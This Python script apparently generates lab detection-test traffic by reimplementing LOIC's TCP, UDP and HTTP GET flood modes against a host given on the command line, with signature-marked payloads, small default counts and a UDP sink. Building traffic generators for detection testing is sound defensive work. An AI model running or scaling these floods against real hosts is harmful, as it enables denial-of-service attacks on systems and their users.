#!/usr/bin/env python3
"""Lab-only reimplementation of LOIC's documented flood wire behaviour.

This is NOT LOIC and runs none of its code. LOIC (Low Orbit Ion Cannon) is a Windows GUI tool;
its only unattended interface is the HIVEMIND IRC C2 channel, which is out of scope for this lab
(references/safety.md). The public tool documents three flood modes this script reimplements for
detection-test traffic:

  tcp   a TCP connect flood: each connection opens a fresh socket to the victim on port 80 and
        sends LOIC's configurable "TCP / UDP message" string, whose signature marker is the tool's
        own name "Low Orbit Ion Cannon".
  udp   a UDP datagram flood: the same signature message string, one datagram per send.
  http  an HTTP GET flood: GET requests carrying the signature token in the query string.
  benign  a few ordinary HTTP GETs with no signature, for contrast.

Only the Python standard library is used. The generator exits 0 on success and non-zero on failure,
and NEVER falls back to another mode. Usage: loic_reimpl.py <host> <tcp|udp|http|benign>  |  --sink
"""
import os
import socket
import sys
import time

STARTUP_SECONDS = 2.0
PORT = 80
# LOIC's signature is its own name, sent in the configurable TCP/UDP message field. The classic
# public default message carries the "Low Orbit Ion Cannon" marker a detector keys on; it is a
# detection string, not a weapon (references/safety.md rule 2).
SIGNATURE = "Low Orbit Ion Cannon"
MESSAGE = (SIGNATURE + " -- U dun goofed. desudesudesu~\n").encode()
# The HTTP mode carries the same marker as a URL-safe token in the query string.
SIG_TOKEN = "Low_Orbit_Ion_Cannon"


def _int(name, default):
    raw = os.environ.get(name)
    if raw is None:
        return default
    try:
        value = int(raw.strip())
    except (TypeError, ValueError):
        sys.exit(f"Error: {name}={raw!r} is not an integer.")
    if value < 1:
        sys.exit(f"Error: {name}={raw!r} must be >= 1.")
    return value


def tcp_flood(host):
    """TCP connect flood: a fresh connection per iteration carrying the LOIC signature message."""
    count = _int("TCP_CONNECTIONS", 120)
    opened = 0
    for _ in range(count):
        try:
            with socket.create_connection((host, PORT), timeout=2.0) as sock:
                sock.sendall(MESSAGE)
        except OSError:
            pass
        else:
            opened += 1
        time.sleep(0.03)
    print(f"tcp: opened {opened}/{count} connection(s) carrying the LOIC signature to {host}:{PORT}", flush=True)
    if opened < count:
        sys.exit(f"Error: only opened {opened}/{count} TCP connection(s).")


def udp_flood(host):
    """UDP datagram flood: one datagram per send carrying the LOIC signature message."""
    count = _int("UDP_DATAGRAMS", 200)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sent = 0
    for _ in range(count):
        try:
            sock.sendto(MESSAGE, (host, PORT))
        except OSError:
            pass
        else:
            sent += 1
        time.sleep(0.01)
    sock.close()
    print(f"udp: sent {sent}/{count} datagram(s) carrying the LOIC signature to {host}:{PORT}", flush=True)
    if sent < count:
        sys.exit(f"Error: only sent {sent}/{count} UDP datagram(s).")


def http_get(host, path):
    request = (
        f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
        "User-Agent: LOIC/1.0\r\nConnection: close\r\n\r\n"
    ).encode()
    try:
        with socket.create_connection((host, PORT), timeout=2.0) as sock:
            sock.settimeout(2.0)
            sock.sendall(request)
            while sock.recv(4096):
                pass
    except OSError:
        return False
    return True


def http_flood(host):
    """HTTP GET flood: each request carries the LOIC signature token in the query string."""
    count = _int("HTTP_REQUESTS", 120)
    ok = 0
    for i in range(count):
        if http_get(host, f"/?id={SIG_TOKEN}&seq={i}"):
            ok += 1
        time.sleep(0.03)
    print(f"http: sent {ok}/{count} GET(s) carrying the LOIC signature token to {host}:{PORT}", flush=True)
    if ok < count:
        sys.exit(f"Error: only completed {ok}/{count} HTTP request(s).")


def benign(host):
    """A few ordinary HTTP GETs with no signature, for contrast."""
    count = _int("BENIGN_REQUESTS", 5)
    ok = 0
    for _ in range(count):
        if http_get(host, "/"):
            ok += 1
        time.sleep(1.0)
    print(f"benign: sent {ok}/{count} ordinary GET(s) to {host}:{PORT}", flush=True)
    if ok < count:
        sys.exit(f"Error: only completed {ok}/{count} benign request(s).")


def run_sink():
    """UDP sink on the victim's port 80: absorb datagrams so they are delivered, send nothing."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", PORT))
    print(f"sink: absorbing UDP on 0.0.0.0:{PORT}", flush=True)
    while True:
        try:
            sock.recvfrom(4096)
        except OSError:
            break


FLOODS = {"tcp": tcp_flood, "udp": udp_flood, "http": http_flood, "benign": benign}


def main(argv):
    if len(argv) == 1 and argv[0] == "--sink":
        run_sink()
        return 0
    if len(argv) != 2:
        sys.exit("usage: loic_reimpl.py <host> <tcp|udp|http|benign>  |  --sink")
    host, mode = argv
    if mode not in FLOODS:
        sys.exit(f"Error: mode '{mode}' is not tcp, udp, http or benign.")
    time.sleep(STARTUP_SECONDS)   # let tcpdump start
    FLOODS[mode](host)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
